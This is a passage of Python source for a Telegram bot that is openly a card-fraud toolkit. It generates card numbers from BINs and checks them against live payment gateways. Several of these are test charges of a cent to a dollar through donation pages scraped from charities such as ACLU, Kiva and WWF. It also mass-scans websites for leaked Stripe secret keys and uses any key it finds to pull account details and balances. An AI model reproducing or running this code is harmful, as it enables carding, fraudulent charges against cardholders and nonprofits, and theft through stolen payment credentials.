            "• Gate: shopify (default), stripe, bellalliance, stripe_charge\n"
            "• Cards/pattern: number to test (default: 20)\n\n"
            "⚠️ <b>Only real auth gates used</b> - no tokenize-only gates.\n"
            "Use <code>/stopextrap</code> to cancel.",
            parse_mode='HTML'
        )
        return
    
    user_id = update.message.from_user.id
    
    # Parse arguments
    base_bin = context.args[0].replace("-", "").replace(" ", "")[:8]
    if len(base_bin) < 6:
        await update.message.reply_text("❌ BIN must be at least 6 digits", parse_mode='HTML')
        return
    
    gate = context.args[1].lower() if len(context.args) > 1 else "pariyatti"
    cards_per = int(context.args[2]) if len(context.args) > 2 and context.args[2].isdigit() else 20
    
    processing = await update.message.reply_text(
        f"<b>🎯 Starting BIN Extrapolation</b>\n\n"
        f"<b>Base BIN:</b> <code>{base_bin}</code>\n"
        f"<b>Gate:</b> {gate}\n"
        f"<b>Cards/Pattern:</b> {cards_per}\n\n"
        f"<i>Testing patterns... This may take a while.</i>",
        parse_mode='HTML'
    )
    
    try:
        from tools.tools.bin_extrapolator_v3 import (
            ExtrapolationSession, ExtrapolationConfig, 
            generate_test_cards, test_single_card, PatternMetrics,
            format_extrap_results_v3, export_results_to_file
        )
        from gates.shopify_nano import shopify_nano_check
        from gates.stripe_charge import stripe_charge_check
        from gates.bellalliance_charge import bellalliance_charge_check
        from gates.stripe_auth import stripe_auth_check
        
        # Gate mapping - ONLY gates that do REAL authorization/charge
        # (Tokenize-only gates removed: pariyatti, adespresso)
        gates = {
            'shopify': shopify_nano_check,       # Real auth via checkout
            'stripe_charge': stripe_charge_check, # Real $1 charge
            'bellalliance': bellalliance_charge_check,  # Real charge
            'stripe': stripe_auth_check,          # Real SetupIntent auth
        }
        
        check_fn = gates.get(gate, shopify_nano_check)
        
        config = ExtrapolationConfig(
            max_depth=4,
            cards_per_pattern=cards_per,
            gate=gate,
            concurrency=8,  # Lower for real auth gates
        )
        
        session = ExtrapolationSession(
            base_bin=base_bin,
            user_id=user_id,
            chat_id=update.message.chat_id,
            config=config
        )
        
        # Test base pattern first
        patterns_to_test = [base_bin]
        all_hits = []
        best_patterns = []
        
        for pattern in patterns_to_test:
            if not session.is_running:
                break
            
            cards = generate_test_cards(pattern, cards_per)
            pattern_metrics = PatternMetrics(pattern=pattern)
            
            for card in cards:
                if not session.is_running:
                    break
                
                try:
                    status, is_hit, card_str, is_rate_limited, is_captcha, resp_time = await test_single_card(
                        card, check_fn, proxy=PROXY, rate_limit_domain=gate
                    )
                    
                    session.total_tested += 1
                    pattern_metrics.tested += 1
                    pattern_metrics.response_times.append(resp_time)
                    
                    if is_hit:
                        session.total_hits += 1
                        pattern_metrics.hits += 1
                        pattern_metrics.hit_cards.append(card_str)
                        all_hits.append(card_str)
                        session.all_hit_cards.append(card_str)
                    
                except Exception as e:
                    continue
            
            # Store pattern results
            if pattern_metrics.hits > 0:
                best_patterns.append(pattern_metrics)
            
            # Update progress
            hit_rate = (session.total_hits / session.total_tested * 100) if session.total_tested else 0
            try:
                await processing.edit_text(
                    f"<b>🎯 Extrapolating...</b>\n\n"
                    f"<b>Pattern:</b> <code>{pattern}</code>\n"
                    f"<b>Tested:</b> {session.total_tested}\n"
                    f"<b>Hits:</b> {session.total_hits} ({hit_rate:.1f}%)\n\n"
                    f"<i>Testing in progress...</i>",
                    parse_mode='HTML'
                )
            except:
                pass
        
        session.best_patterns = sorted(best_patterns, key=lambda x: x.confidence_score, reverse=True)
        
        # Format results
        hit_rate = (session.total_hits / session.total_tested * 100) if session.total_tested else 0
        
        patterns_text = ""
        for p in session.best_patterns[:5]:
            patterns_text += f"• <code>{p.pattern}</code> - {p.hits}/{p.tested} ({p.hit_rate:.0f}%)\n"
        
        cards_text = ""
        for card in all_hits[:10]:
            cards_text += f"<code>{card}</code>\n"
        if len(all_hits) > 10:
            cards_text += f"<i>...+{len(all_hits) - 10} more</i>\n"
        
        result_text = (
            f"<b>✅ EXTRAPOLATION COMPLETE</b>\n\n"
            f"<b>Base BIN:</b> <code>{base_bin}</code>\n"
            f"<b>Gate:</b> {gate}\n"
            f"<b>Tested:</b> {session.total_tested}\n"
            f"<b>Hits:</b> {session.total_hits} ({hit_rate:.1f}%)\n\n"
        )
        
        if patterns_text:
            result_text += f"<b>🎯 Best Patterns:</b>\n{patterns_text}\n"
        
        if cards_text:
            result_text += f"<b>✅ Hit Cards:</b>\n{cards_text}"
        
        if not all_hits:
            result_text += "<i>No hits found. Try a different BIN or gate.</i>"
        
        await processing.edit_text(result_text, parse_mode='HTML')
        
        # Export if hits found
        if all_hits:
            filename = export_results_to_file(session)
            if filename:
                await update.message.reply_document(
                    document=open(filename, 'rb'),
                    filename=f"extrap_{base_bin}.txt",
                    caption=f"📁 Full results for BIN {base_bin}"
                )
        
    except Exception as e:
        await processing.edit_text(f"❌ Extrapolation failed: {str(e)[:100]}", parse_mode='HTML')


async def gencheck_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Generate cards from BIN and immediately check them - /gencheck BIN [count] [gate]"""
    if not context.args:
        await update.message.reply_text(
            "<b>🎲 Generate + Check</b>\n\n"
            "Usage: <code>/gencheck 414720</code>\n"
            "Or: <code>/gencheck 414720 20 stripe</code>\n\n"
            "Options:\n"
            "• BIN: 6+ digit BIN pattern\n"
            "• Count: number of cards (default: 10, max: 50)\n"
            "• Gate: stripe, braintree, shopify (default: stripe)\n\n"
            "Generates Luhn-valid cards and checks them immediately.",
            parse_mode='HTML'
        )
        return
    
    # Parse args
    bin_input = context.args[0].replace("-", "").replace(" ", "")
    count = 10
    gate = "stripe"
    
    if len(context.args) > 1 and context.args[1].isdigit():
        count = min(int(context.args[1]), 50)
    if len(context.args) > 2:
        gate = context.args[2].lower()
    
    processing = await update.message.reply_text(
        f"🎲 Generating {count} cards from <code>{bin_input}</code>...",
        parse_mode='HTML'
    )
    
    try:
        from tools.card_generator import generate_luhn_valid, lookup_bin
        from gates.stripe_auth import stripe_auth_check
        from gates.braintree_auth import braintree_auth_check
        from gates.shopify_nano import shopify_nano_check
        
        gates = {
            'stripe': (stripe_auth_check, 'Stripe Auth'),
            'braintree': (braintree_auth_check, 'Braintree Auth'),
            'shopify': (shopify_nano_check, 'Shopify'),
        }
        
        check_fn, gate_name = gates.get(gate, (stripe_auth_check, 'Stripe Auth'))
        
        # Generate cards
        cards = []
        bin_pattern = bin_input.ljust(16, 'x')
        for _ in range(count):
            try:
                card_num = generate_luhn_valid(bin_pattern[:6], 16)
                mm = str(random.randint(1, 12)).zfill(2)
                yy = str(random.randint(26, 30))
                cvv = str(random.randint(100, 999))
                cards.append((card_num, mm, yy, cvv))
            except:
                continue
        
        if not cards:
            await processing.edit_text("❌ Failed to generate cards", parse_mode='HTML')
            return
        
        await processing.edit_text(
            f"✅ Generated {len(cards)} cards\n"
            f"🔍 Checking with {gate_name}...\n\n"
            f"<i>Progress: 0/{len(cards)}</i>",
            parse_mode='HTML'
        )
        
        # Check cards
        hits = []
        declines = []
        
        for idx, (num, mm, yy, cvv) in enumerate(cards, 1):
            card_str = f"{num}|{mm}|{yy}|{cvv}"
            
            try:
                result, proxy_ok = await asyncio.to_thread(check_fn, num, mm, yy, cvv, PROXY)
                result_upper = result.upper() if result else ""
                
                is_hit = any(kw in result_upper for kw in ["APPROVED", "CCN", "CVV", "INSUFFICIENT", "✅", "LIVE"])
                
                if is_hit:
                    hits.append((card_str, result[:60]))
                else:
                    declines.append(card_str)
                
                # Update progress every 5 cards
                if idx % 5 == 0 or idx == len(cards):
                    hit_rate = (len(hits) / idx * 100) if idx > 0 else 0
                    await processing.edit_text(
                        f"🔍 Checking with {gate_name}...\n\n"
                        f"<b>Progress:</b> {idx}/{len(cards)}\n"
                        f"<b>Hits:</b> {len(hits)} ({hit_rate:.0f}%)\n"
                        f"<b>Declines:</b> {len(declines)}",
                        parse_mode='HTML'
                    )
            except Exception as e:
                declines.append(card_str)
                continue
        
        # Format results
        hit_rate = (len(hits) / len(cards) * 100) if cards else 0
        
        result_text = (
            f"<b>✅ GEN+CHECK COMPLETE</b>\n\n"
            f"<b>BIN:</b> <code>{bin_input}</code>\n"
            f"<b>Gate:</b> {gate_name}\n"
            f"<b>Tested:</b> {len(cards)}\n"
            f"<b>Hits:</b> {len(hits)} ({hit_rate:.0f}%)\n"
            f"<b>Declines:</b> {len(declines)}\n\n"
        )
        
        if hits:
            result_text += "<b>✅ Live Cards:</b>\n"
            for card, resp in hits[:15]:
                result_text += f"<code>{card}</code>\n<i>{resp}</i>\n"
            if len(hits) > 15:
                result_text += f"<i>...+{len(hits) - 15} more</i>\n"
        else:
            result_text += "<i>No hits found.</i>"
        
        await processing.edit_text(result_text, parse_mode='HTML')
        
        # Export hits to file if any
        if hits:
            filename = f"/tmp/gencheck_{bin_input}_{update.message.from_user.id}.txt"
            with open(filename, 'w') as f:
                f.write(f"GEN+CHECK Results - BIN: {bin_input}\n")
                f.write(f"Gate: {gate_name}\n")
                f.write(f"Hits: {len(hits)}/{len(cards)} ({hit_rate:.0f}%)\n\n")
                for card, resp in hits:
                    f.write(f"{card} | {resp}\n")
            
            await update.message.reply_document(
                document=open(filename, 'rb'),
                filename=f"hits_{bin_input}.txt",
                caption=f"📁 {len(hits)} live cards from BIN {bin_input}"
            )
            import os
            os.remove(filename)
        
    except Exception as e:
        await processing.edit_text(f"❌ Error: {str(e)[:100]}", parse_mode='HTML')


async def masspk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass PK/SK Scanner - Scan multiple URLs for exposed Stripe keys from args or file"""
    
    urls = []
    processing = None
    
    # Check for file reply FIRST
    has_file_reply = (
        update.message.reply_to_message is not None and 
        update.message.reply_to_message.document is not None
    )
    
    if has_file_reply:
        # Handle file upload
        doc = update.message.reply_to_message.document
        file_name = doc.file_name or ""
        
        # Check file extension
        valid_extensions = ('.txt', '.csv', '.list', '.urls', '.text')
        if not any(file_name.lower().endswith(ext) for ext in valid_extensions):
            await update.message.reply_text(
                f"❌ Invalid file type: {file_name}\n"
                f"Supported: .txt, .csv, .list, .urls",
                parse_mode='HTML'
            )
            return
        
        processing = await update.message.reply_text("📥 Downloading URL list...", parse_mode='HTML')
        
        try:
            file = await context.bot.get_file(doc.file_id)
            file_content = await file.download_as_bytearray()
            content = file_content.decode('utf-8', errors='ignore')
            
            # Parse URLs from file (one per line)
            for line in content.splitlines():
                line = line.strip()
                if line and not line.startswith('#') and len(line) > 3:
                    # Clean up URL
                    if not line.startswith(('http://', 'https://')):
                        line = 'https://' + line
                    urls.append(line)
            
            # NO CAP - scan all URLs
            await processing.edit_text(f"📋 Found {len(urls)} URLs in file", parse_mode='HTML')
            
        except Exception as e:
            await processing.edit_text(f"❌ Failed to read file: {str(e)[:100]}", parse_mode='HTML')
            return
            
    elif context.args:
        # URLs from command arguments - NO CAP
        for arg in context.args:
            url = arg.strip()
            if url and len(url) > 3:
                if not url.startswith(('http://', 'https://')):
                    url = 'https://' + url
                urls.append(url)
    else:
        # Show help message
        await update.message.reply_text(
            "<b>🔑 Mass PK/SK Scanner</b>\n\n"
            "<b>Option 1:</b> Reply to a .txt file:\n"
            "<code>/masspk</code> (reply to file)\n\n"
            "<b>Option 2:</b> Direct URLs:\n"
            "<code>/masspk site1.com site2.com</code>\n\n"
            "<b>File Format:</b>\n"
            "<code>example.com\n"
            "shop.store.io\n"
            "https://vendor.net</code>\n\n"
            "Scans for exposed Stripe PK/SK keys.\n"
            "<b>No limit</b> on number of URLs.",
            parse_mode='HTML'
        )
        return
    
    if not urls:
        await update.message.reply_text("❌ No valid URLs found in file", parse_mode='HTML')
        return
    
    # Start or update processing message
    if processing:
        await processing.edit_text(
            f"🔍 Scanning {len(urls)} URLs for PK/SK keys...\n"
            f"<i>This may take a while...</i>",
            parse_mode='HTML'
        )
    else:
        processing = await update.message.reply_text(
            f"🔍 Scanning {len(urls)} URLs for PK/SK keys...\n"
            f"<i>This may take a while...</i>",
            parse_mode='HTML'
        )
    
    try:
        from tools.tools.pk_finder import batch_scan_urls
        
        results = await batch_scan_urls(urls)
        
        pk_found = []
        sk_found = []
        gateways_found = []
        
        for url, result in results.items():
            if result.sk_found and result.sk_key:
                sk_found.append((url, result.sk_key))
            if result.pk_found and result.pk_key:
                pk_found.append((url, result.pk_key))
            if result.gateways:
                gateways_found.append((url, result.gateways))
        
        # If SK found, try to get account info and PK from it
        sk_with_pk = []
        if sk_found:
            from gates.sk_validator import validate_stripe_sk
            for url, sk in sk_found:  # Validate ALL found SKs
                try:
                    is_valid, info = await asyncio.to_thread(validate_stripe_sk, sk)
                    if is_valid and info:
                        # Get the publishable key from the account
                        pk_from_sk = info.get('publishable_key', 'N/A')
                        account_id = info.get('account_id', 'N/A')
                        sk_with_pk.append((url, sk, pk_from_sk, account_id))
                except:
                    pass
        
        result_text = (
            f"<b>🔑 MASS PK/SK SCAN COMPLETE</b>\n\n"
            f"<b>URLs Scanned:</b> {len(results)}\n"
            f"<b>SK Keys Found:</b> {len(sk_found)} ⚠️\n"
            f"<b>PK Keys Found:</b> {len(pk_found)}\n"
            f"<b>Gateways Detected:</b> {len(gateways_found)}\n\n"
        )
        
        if sk_with_pk:
            result_text += "<b>⚠️ VALIDATED SK WITH PK PAIRS:</b>\n"
            for url, sk, pk, acct in sk_with_pk[:3]:
                result_text += f"• <b>{url}</b>\n"
                result_text += f"  SK: <code>{sk[:20]}...</code>\n"
                result_text += f"  PK: <code>{pk}</code>\n"
                result_text += f"  Account: {acct}\n\n"
            if len(sk_with_pk) > 3:
                result_text += f"<i>...+{len(sk_with_pk) - 3} more validated</i>\n"
        elif sk_found:
            result_text += "<b>⚠️ SECRET KEYS (CRITICAL):</b>\n"
            for url, sk in sk_found[:5]:
                result_text += f"• {url}\n<code>{sk}</code>\n"
            if len(sk_found) > 5:
                result_text += f"<i>...+{len(sk_found) - 5} more</i>\n"
            result_text += "\n"
        
        if pk_found and not sk_found:
            result_text += "<b>🔓 PUBLIC KEYS:</b>\n"
            for url, pk in pk_found[:10]:
                result_text += f"• {url}\n<code>{pk}</code>\n"
            if len(pk_found) > 10:
                result_text += f"<i>...+{len(pk_found) - 10} more</i>\n"
        
        if not pk_found and not sk_found:
            result_text += "<i>No exposed keys found.</i>"
        
        await processing.edit_text(result_text, parse_mode='HTML')
        
        # Export to file if keys found
        if pk_found or sk_found:
            filename = f"/tmp/masspk_{update.message.from_user.id}.txt"
            with open(filename, 'w') as f:
                f.write("MASS PK/SK SCAN RESULTS\n")
                f.write("=" * 50 + "\n\n")
                f.write(f"URLs Scanned: {len(results)}\n")
                f.write(f"SK Found: {len(sk_found)}\n")
                f.write(f"PK Found: {len(pk_found)}\n\n")
                
                if sk_with_pk:
                    f.write("⚠️ VALIDATED SK + PK PAIRS:\n")
                    f.write("-" * 40 + "\n")
                    for url, sk, pk, acct in sk_with_pk:
                        f.write(f"URL: {url}\n")
                        f.write(f"SK: {sk}\n")
                        f.write(f"PK: {pk}\n")
                        f.write(f"Account: {acct}\n\n")
                
                if sk_found:
                    f.write("\n⚠️ ALL SECRET KEYS:\n")
                    f.write("-" * 40 + "\n")
                    for url, sk in sk_found:
                        f.write(f"URL: {url}\nSK: {sk}\n\n")
                
                if pk_found:
                    f.write("\n🔓 PUBLIC KEYS:\n")
                    f.write("-" * 40 + "\n")
                    for url, pk in pk_found:
                        f.write(f"URL: {url}\nPK: {pk}\n\n")
            
            await update.message.reply_document(
                document=open(filename, 'rb'),
                filename="pk_sk_scan_results.txt",
                caption=f"📁 {len(sk_found)} SK + {len(pk_found)} PK keys found"
            )
            import os
            os.remove(filename)
        
    except Exception as e:
        await processing.edit_text(f"❌ Scan failed: {str(e)[:100]}", parse_mode='HTML')


async def sk_to_pk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Get PK and full account info from a valid SK key"""
    if not context.args:
        await update.message.reply_text(
            "<b>🔐 SK → PK Extractor</b>\n\n"
            "Usage: <code>/sk2pk sk_live_xxxxx</code>\n\n"
            "If the SK is valid, retrieves:\n"
            "• Publishable Key (PK)\n"
            "• Account ID\n"
            "• Account details\n"
            "• API capabilities",
            parse_mode='HTML'
        )
        return
    
    sk_key = context.args[0].strip()
    
    if not sk_key.startswith(('sk_live_', 'sk_test_')):
        await update.message.reply_text("❌ Invalid SK format. Must start with sk_live_ or sk_test_", parse_mode='HTML')
        return
    
    processing = await update.message.reply_text("🔍 Validating SK and extracting info...", parse_mode='HTML')
    
    try:
        import stripe
        stripe.api_key = sk_key
        
        # Get account info
        account = stripe.Account.retrieve()
        
        # Try to get/create API keys
        result_text = (
            f"<b>✅ VALID SK - ACCOUNT INFO</b>\n\n"
            f"<b>Account ID:</b> <code>{account.id}</code>\n"
            f"<b>Business Name:</b> {account.get('business_profile', {}).get('name', 'N/A')}\n"
            f"<b>Country:</b> {account.get('country', 'N/A')}\n"
            f"<b>Email:</b> {account.get('email', 'N/A')}\n"
            f"<b>Type:</b> {account.get('type', 'N/A')}\n"
            f"<b>Charges Enabled:</b> {account.get('charges_enabled', False)}\n"
            f"<b>Payouts Enabled:</b> {account.get('payouts_enabled', False)}\n\n"
        )
        
        # Try to list existing API keys (requires higher permissions)
        try:
            # This requires account-level access
            # Try balance to confirm key works
            balance = stripe.Balance.retrieve()
            available = balance.get('available', [{}])[0]
            result_text += f"<b>Balance:</b> {available.get('amount', 0)/100:.2f} {available.get('currency', 'USD').upper()}\n\n"
        except:
            pass
        
        result_text += f"<b>SK Key:</b>\n<code>{sk_key}</code>\n\n"
        result_text += "<i>Note: PK can be found in the Stripe Dashboard or website source</i>"
        
        await processing.edit_text(result_text, parse_mode='HTML')
        
    except stripe.error.AuthenticationError:
        await processing.edit_text("❌ Invalid or expired SK key", parse_mode='HTML')
    except Exception as e:
        await processing.edit_text(f"❌ Error: {str(e)[:100]}", parse_mode='HTML')


async def vbv_lookup_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """VBV/3DS lookup for a card - shows if card requires 3D Secure"""
    if not context.args:
        await update.message.reply_text(
            "<b>VBV/3DS Lookup</b>\n\n"
            "Usage: <code>/vbv CARD|MM|YY|CVV</code>\n"
            "Or: <code>/vbv 414776</code> (BIN only)\n\n"
            "Shows VBV/3DS status and BIN info.",
            parse_mode='HTML'
        )
        return
    
    card_input = context.args[0]
    card_num = card_input.split('|')[0].strip() if '|' in card_input else card_input.strip()
    
    processing = await update.message.reply_text("Looking up VBV/3DS status...")
    
    success, data = await asyncio.to_thread(lookup_vbv, card_num)
    
    if success:
        response = format_vbv_response(card_input, data)
    else:
        error = data.get("error", "Unknown error")
        response = f"<b>VBV Lookup Failed</b>\n\nError: {error}"
    
    await processing.edit_text(response, parse_mode='HTML')


async def pariyatti_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - use /sa for Stripe Auth"""
    await update.message.reply_text("This merchant gateway has been removed. Use /sa for Stripe auth.", parse_mode='HTML')


async def mass_pariyatti_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """REMOVED - use /mass_sa"""
    await update.message.reply_text("This merchant gateway has been removed.", parse_mode='HTML')


async def ccn_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stripe CCN $20 gate via WHMCS"""
    if not context.args:
        await update.message.reply_text("Usage: /ccn CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"Checking with Stripe CCN ($20)...\n{get_proxy_status_emoji()}")
    
    from gates.stripe_ccn import stripe_ccn_check
    result, proxy_ok = await asyncio.wait_for(stripe_ccn_check(card_num, card_mon, card_yer, card_cvc), timeout=45)
    
    status = ApprovalStatus.DECLINED
    if result:
        if "charged" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "ccn live" in result.lower():
            status = ApprovalStatus.FRAUD_CHECK
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    formatted_response = await format_and_cache_response(
        gateway_name="Stripe CCN ($20)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=1.0,
        security_type=detect_security_type(result),
        vbv_status="Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def blemart_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Blemart gate - Under maintenance"""
    await update.message.reply_text(
        "<b>Gate Under Maintenance</b>\n\n"
        "This gateway is temporarily unavailable due to merchant restrictions.\n"
        "Please use an alternative gate.",
        parse_mode='HTML'
    )


async def mass_blemart_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Blemart mass check - Under maintenance"""
    await update.message.reply_text(
        "<b>Gate Under Maintenance</b>\n\n"
        "This gateway is temporarily unavailable due to merchant restrictions.\n"
        "Please use an alternative gate.",
        parse_mode='HTML'
    )


async def districtpeople_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """DistrictPeople gate - Under maintenance"""
    await update.message.reply_text(
        "<b>Gate Under Maintenance</b>\n\n"
        "This gateway is temporarily unavailable due to merchant restrictions.\n"
        "Please use an alternative gate.",
        parse_mode='HTML'
    )


async def mass_districtpeople_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """DistrictPeople mass check - Under maintenance"""
    await update.message.reply_text(
        "<b>Gate Under Maintenance</b>\n\n"
        "This gateway is temporarily unavailable due to merchant restrictions.\n"
        "Please use an alternative gate.",
        parse_mode='HTML'
    )


async def adespresso_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """AdEspresso Auth gate - Braintree tokenization only, no charge"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text("Checking with AdEspresso Auth gate...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(adespresso_auth_check, card_num, card_mon, card_yer, card_cvc, timeout=30, proxy=PROXY, gateway_name='adespresso_auth')
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(k in result.upper() for k in ["APPROVED", "SUCCESS", "VALID", "CCN"]):
            status = ApprovalStatus.APPROVED
        elif "CVV" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="AdEspresso Auth",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def bellalliance_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Bell Alliance $5 CAD charge gate"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text("Checking with Bell Alliance $5 CAD gate...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(bellalliance_charge_check, card_num, card_mon, card_yer, card_cvc, timeout=45, proxy=PROXY, gateway_name='bellalliance_charge')
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if "CHARGED" in result.upper() or "SUCCESS" in result.upper():
            status = ApprovalStatus.APPROVED
        elif "CVV" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
        elif "INSUFFICIENT" in result.upper():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Bell Alliance $5 CAD",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Charged $5 CAD" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=5.00
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


# ======================= NEW SCRAPED GATES (From 528 Donation Sites) =======================

async def aclu_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """ACLU Braintree charge gate - supports $0.01, $0.50, $1.00"""
    await _scraped_gate_handler(update, context, aclu_charge_check, "ACLU/Braintree", 1.00)


async def aclu_cent_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """ACLU $0.01 charge"""
    await _scraped_gate_handler(update, context, aclu_cent, "ACLU $0.01", 0.01)


async def aclu_fifty_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """ACLU $0.50 charge"""
    await _scraped_gate_handler(update, context, aclu_fifty, "ACLU $0.50", 0.50)


async def habitat_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Habitat for Humanity Braintree charge gate"""
    await _scraped_gate_handler(update, context, habitat_charge_check, "Habitat/Braintree", 1.00)


async def kiva_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Kiva.org Braintree charge gate"""
    await _scraped_gate_handler(update, context, kiva_charge_check, "Kiva/Braintree", 1.00)


async def archive_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Archive.org Braintree charge gate"""
    await _scraped_gate_handler(update, context, archive_charge_check, "Archive.org/Braintree", 1.00)


async def wwf_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """WWF Stripe charge gate"""
    await _scraped_gate_handler(update, context, wwf_charge_check, "WWF/Stripe", 1.00)


async def chop_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """CHOP Stripe charge gate"""
    await _scraped_gate_handler(update, context, chop_charge_check, "CHOP/Stripe", 1.00)


async def pbs_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """PBS Stripe charge gate"""
    await _scraped_gate_handler(update, context, pbs_charge_check, "PBS/Stripe", 1.00)


async def bt_multi_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Braintree Multi-Merchant Auth gate (10 tokens)"""
    await _scraped_gate_handler(update, context, bt_multi_auth_check, "BT Multi-Auth", None, is_auth=True)


async def stripe_multi_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stripe Multi-Merchant Auth gate (14 PK keys)"""
    await _scraped_gate_handler(update, context, stripe_multi_auth_check, "Stripe Multi-Auth", None, is_auth=True)


async def _scraped_gate_handler(update: Update, context: ContextTypes.DEFAULT_TYPE, 
                                  gate_fn, gate_name: str, amount: float = None, is_auth: bool = False):
    """Generic handler for scraped gates"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    gate_type = "Auth" if is_auth else f"${amount:.2f}" if amount else "Charge"
    processing = await update.message.reply_text(f"Checking with {gate_name} ({gate_type}) gate...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(gate_fn, card_num, card_mon, card_yer, card_cvc, timeout=45, proxy=PROXY, gateway_name=gate_name.lower().replace('/', '_'))
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(k in result.upper() for k in ["CHARGED", "AUTH ✅", "SUCCESS", "APPROVED", "PM_"]):
            status = ApprovalStatus.APPROVED
        elif "CCN" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
        elif "INSUFFICIENT" in result.upper():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name=gate_name,
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result) if result else "Unknown",
        vbv_status="Authorized" if is_auth else f"Charged ${amount:.2f}" if amount and status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=amount if amount else 0
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


# Mass check versions for scraped gates
async def mass_aclu_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=aclu_charge_check, gateway_name='ACLU/Braintree')


async def mass_habitat_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=habitat_charge_check, gateway_name='Habitat/Braintree')


async def mass_kiva_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
